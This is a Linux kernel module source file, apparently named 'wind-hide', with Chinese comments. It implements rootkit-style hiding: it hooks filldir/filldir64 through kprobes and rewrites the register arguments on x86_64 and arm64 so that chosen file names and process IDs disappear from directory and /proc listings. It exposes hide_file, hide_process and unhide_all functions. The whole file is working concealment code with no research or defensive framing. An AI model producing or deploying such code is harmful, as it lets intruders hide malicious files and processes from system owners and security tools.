#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/namei.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/limits.h>
#include <linux/atomic.h>
#include <asm/ptrace.h>
#include "process.h"

#define MAX_HIDDEN_FILES 16
#define MAX_HIDDEN_PIDS  64

static char  hidden_files[MAX_HIDDEN_FILES][NAME_MAX + 1];   /* 修正: +1 留 NUL */
static int   hidden_file_count = 0;
static pid_t hidden_pids[MAX_HIDDEN_PIDS];
static int   hidden_pid_count = 0;

static const char dot_name[] = ".";

static unsigned long hit_total;
module_param(hit_total, ulong, 0444);

static const char *const cand_names[] = {
	"filldir64",
	"filldir",
	"compat_filldir",
	"__cfi_filldir",
	"__pfx_filldir",
	"__pfx_filldir64",
};
static struct kprobe kps[ARRAY_SIZE(cand_names)];
static bool         kps_tried[ARRAY_SIZE(cand_names)];

static int filldir_pre_handler(struct kprobe *p, struct pt_regs *regs);

static bool name_is_hidden(const char *name, int namlen)
{
	int i;

	for (i = 0; i < hidden_file_count; i++) {
		size_t len = strlen(hidden_files[i]);
		if (namlen == (int)len &&
		    memcmp(name, hidden_files[i], len) == 0)
			return true;
	}

	if (namlen > 0 && namlen <= 8) {
		char buf[16];
		long v;

		memcpy(buf, name, namlen);
		buf[namlen] = '\0';
		if (kstrtol(buf, 10, &v) == 0) {
			for (i = 0; i < hidden_pid_count; i++)
				if (hidden_pids[i] == (pid_t)v)
					return true;
		}
	}
	return false;
}

static int filldir_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *name;
	int namlen;

	(void)p;

#if defined(CONFIG_ARM64)
	name   = (const char *)(uintptr_t)regs->regs[1];
	namlen = (int)regs->regs[2];
#elif defined(CONFIG_X86_64)
	name   = (const char *)(uintptr_t)regs->si;
	namlen = (int)regs->dx;
#else
	return 0;
#endif

	hit_total++;

	if (!name || namlen <= 0 || namlen > NAME_MAX)   /* 修正: 原来 >= */
		return 0;

	if (name_is_hidden(name, namlen)) {
#if defined(CONFIG_ARM64)
		regs->regs[1] = (unsigned long)(uintptr_t)dot_name;
		regs->regs[2] = 1;
#elif defined(CONFIG_X86_64)
		regs->si = (unsigned long)(uintptr_t)dot_name;
		regs->dx = 1;
#endif
	}
	return 0;
}

static int ensure_registered(void)
{
	int ok = 0;
	int i;

	for (i = 0; i < (int)ARRAY_SIZE(cand_names); i++) {
		int ret;

		if (kps_tried[i])
			continue;
		kps_tried[i] = true;

		memset(&kps[i], 0, sizeof(kps[i]));
		kps[i].symbol_name = cand_names[i];
		kps[i].pre_handler = filldir_pre_handler;

		ret = register_kprobe(&kps[i]);
		if (ret == 0) {
			pr_info("[wind-hide] kprobe 挂 %s addr=%px 成功\n",
				cand_names[i], kps[i].addr);
			ok = 1;
		} else {
			pr_info("[wind-hide] kprobe 挂 %s 失败 ret=%d\n",
				cand_names[i], ret);
			memset(&kps[i], 0, sizeof(kps[i]));
		}
	}
	return ok ? 0 : -ENOENT;
}

int hide_file(const char *path)
{
	const char *base;
	size_t base_len;
	int i;
	int ret;

	if (!path)
		return -EINVAL;

	base = strrchr(path, '/');
	base = base ? base + 1 : path;
	base_len = strlen(base);

	if (base_len == 0 || base_len > NAME_MAX)
		return -EINVAL;

	if (hidden_file_count >= MAX_HIDDEN_FILES)
		return -ENOSPC;

	for (i = 0; i < hidden_file_count; i++)
		if (!strcmp(hidden_files[i], base))
			return ensure_registered();

	strscpy(hidden_files[hidden_file_count], base, sizeof(hidden_files[0]));
	hidden_file_count++;

	ret = ensure_registered();
	if (ret)
		pr_info("[wind-hide] hide_file(%s) 注册探针失败 ret=%d\n", base, ret);
	return ret;
}

int hide_process(pid_t pid)
{
	int i;
	int ret;

	if (pid <= 0)
		return -EINVAL;

	if (hidden_pid_count >= MAX_HIDDEN_PIDS)
		return -ENOSPC;

	for (i = 0; i < hidden_pid_count; i++)
		if (hidden_pids[i] == pid)
			return ensure_registered();

	hidden_pids[hidden_pid_count++] = pid;
	ret = ensure_registered();
	pr_info("[wind-hide] hide_process(pid=%d) 探针 ret=%d 已登记=%d\n",
		pid, ret, hidden_pid_count);
	return ret;
}

int unhide_all(void)
{
	int i;

	for (i = 0; i < (int)ARRAY_SIZE(kps); i++) {
		if (kps[i].addr) {
			unregister_kprobe(&kps[i]);
			memset(&kps[i], 0, sizeof(kps[i]));
		}
		kps_tried[i] = false;
	}

	memset(hidden_files, 0, sizeof(hidden_files));
	memset(hidden_pids, 0, sizeof(hidden_pids));
	hidden_file_count = 0;
	hidden_pid_count = 0;
	return 0;
}

MODULE_LICENSE("GPL");